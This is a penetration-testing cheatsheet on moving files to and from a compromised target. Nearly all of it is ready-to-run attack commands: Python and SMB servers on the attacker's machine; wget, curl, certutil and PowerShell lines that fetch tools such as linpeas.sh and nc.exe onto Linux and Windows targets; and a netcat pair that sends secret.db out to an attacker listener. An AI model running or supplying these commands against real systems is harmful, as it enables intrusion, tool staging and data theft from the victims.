# Cheatsheet — File Transfer (to/from target). Authorized only.
```bash
export LHOST=10.10.14.5
```
## Host a file from your box
```bash
python3 -m http.server 80            # serve current dir
# or upload-capable:
python3 -m uploadserver 8000
```
## Pull onto a Linux target
```bash
wget http://$LHOST/linpeas.sh -O /tmp/linpeas.sh
curl http://$LHOST/tool -o /tmp/tool
```
## Pull onto a Windows target
```powershell
certutil -urlcache -f http://LHOST/nc.exe nc.exe
powershell -c "Invoke-WebRequest http://LHOST/tool.exe -OutFile tool.exe"
```
## Exfil back to you (listener catches it)
```bash
# attacker:
nc -lvnp 4444 > out.file
# target:
nc $LHOST 4444 < secret.db
```
## SMB server (great for Windows)
```bash
impacket-smbserver share $(pwd) -smb2support      # target: copy \\LHOST\share\file .
```
**Next:** `hopeup sheet post-exploitation`
